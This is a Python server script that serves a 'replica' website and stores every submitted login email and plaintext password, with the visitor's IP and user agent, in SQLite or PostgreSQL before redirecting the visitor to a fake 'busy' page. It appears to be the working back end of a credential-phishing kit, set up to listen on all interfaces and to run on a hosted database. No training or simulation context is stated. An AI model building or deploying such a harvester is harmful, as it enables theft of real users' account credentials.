#!/usr/bin/env python3
"""Local server for the replica.

Serves the ./site folder. Login POSTs are stored in a local SQLite database,
then the user is redirected to the busy page (POST-Redirect-GET).
"""

from __future__ import annotations

import os
import sqlite3
import sys
from datetime import datetime, timezone
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs

try:
    import psycopg
except ImportError:
    psycopg = None

ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "site")
DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "submissions.db")
DATABASE_URL = os.environ.get("DATABASE_URL", "").strip()
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else int(os.environ.get("PORT", "8765"))


def _pg_dsn() -> str:
    if DATABASE_URL.startswith("postgres://"):
        return "postgresql://" + DATABASE_URL[len("postgres://") :]
    return DATABASE_URL


def init_db() -> None:
    if DATABASE_URL:
        if psycopg is None:
            raise RuntimeError("DATABASE_URL is set but psycopg is not installed")
        with psycopg.connect(_pg_dsn()) as con:
            with con.cursor() as cur:
                cur.execute(
                    """
                    CREATE TABLE IF NOT EXISTS logins (
                        id SERIAL PRIMARY KEY,
                        created_at TEXT NOT NULL,
                        email TEXT NOT NULL,
                        password TEXT NOT NULL,
                        source_page TEXT,
                        user_agent TEXT,
                        remote_addr TEXT
                    )
                    """
                )
            con.commit()
        return

    con = sqlite3.connect(DB_PATH)
    try:
        con.execute(
            """
            CREATE TABLE IF NOT EXISTS logins (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                created_at TEXT NOT NULL,
                email TEXT NOT NULL,
                password TEXT NOT NULL,
                source_page TEXT,
                user_agent TEXT,
                remote_addr TEXT
            )
            """
        )
        con.commit()
    finally:
        con.close()


def save_login(*, email: str, password: str, source_page: str, user_agent: str, remote_addr: str) -> int:
    created_at = datetime.now(timezone.utc).astimezone().isoformat(timespec="seconds")
    if DATABASE_URL:
        if psycopg is None:
            raise RuntimeError("DATABASE_URL is set but psycopg is not installed")
        with psycopg.connect(_pg_dsn()) as con:
            with con.cursor() as cur:
                cur.execute(
                    """
                    INSERT INTO logins (created_at, email, password, source_page, user_agent, remote_addr)
                    VALUES (%s, %s, %s, %s, %s, %s)
                    RETURNING id
                    """,
                    (created_at, email, password, source_page, user_agent, remote_addr),
                )
                row = cur.fetchone()
            con.commit()
            return int(row[0])

    con = sqlite3.connect(DB_PATH)
    try:
        cur = con.execute(
            """
            INSERT INTO logins (created_at, email, password, source_page, user_agent, remote_addr)
            VALUES (?, ?, ?, ?, ?, ?)
            """,
            (created_at, email, password, source_page, user_agent, remote_addr),
        )
        con.commit()
        return int(cur.lastrowid)
    finally:
        con.close()


class Handler(SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=ROOT, **kwargs)

    def do_GET(self):
        # Quiet the Chrome DevTools probe.
        if self.path == "/.well-known/appspecific/com.chrome.devtools.json":
            body = b"{}"
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(body)
            return
        return super().do_GET()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0") or "0")
        raw = self.rfile.read(length) if length > 0 else b""

        content_type = (self.headers.get("Content-Type") or "").split(";", 1)[0].strip().lower()
        fields: dict[str, list[str]] = {}
        if content_type in ("", "application/x-www-form-urlencoded"):
            try:
                fields = parse_qs(raw.decode("utf-8", errors="replace"), keep_blank_values=True)
            except Exception:
                fields = {}

        def first(name: str) -> str:
            values = fields.get(name, [])
            return values[0] if values else ""

        email = first("user").strip()
        password = first("pass")

        # Save when the login form is submitted (or any POST carrying credentials).
        if email or password or "user" in fields or "pass" in fields:
            row_id = save_login(
                email=email,
                password=password,
                source_page=self.path,
                user_agent=self.headers.get("User-Agent", ""),
                remote_addr=self.client_address[0] if self.client_address else "",
            )
            print(f"[login] saved submission #{row_id} email={email!r}")

        # PRG: redirect to the busy page.
        self.send_response(303)
        self.send_header("Location", "/busy.html")
        self.send_header("Content-Length", "0")
        self.send_header("Cache-Control", "no-store")
        self.end_headers()


if __name__ == "__main__":
    if not os.path.isdir(ROOT):
        print(f"Missing site folder: {ROOT}")
        sys.exit(1)
    init_db()
    os.chdir(ROOT)
    host = os.environ.get("HOST", "0.0.0.0")
    server = ThreadingHTTPServer((host, PORT), Handler)
    print(f"Serving replica at http://{host}:{PORT}/")
    print(f"Root: {ROOT}")
    print(f"Database: {'PostgreSQL (DATABASE_URL)' if DATABASE_URL else DB_PATH}")
    print("Press Ctrl+C to stop.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
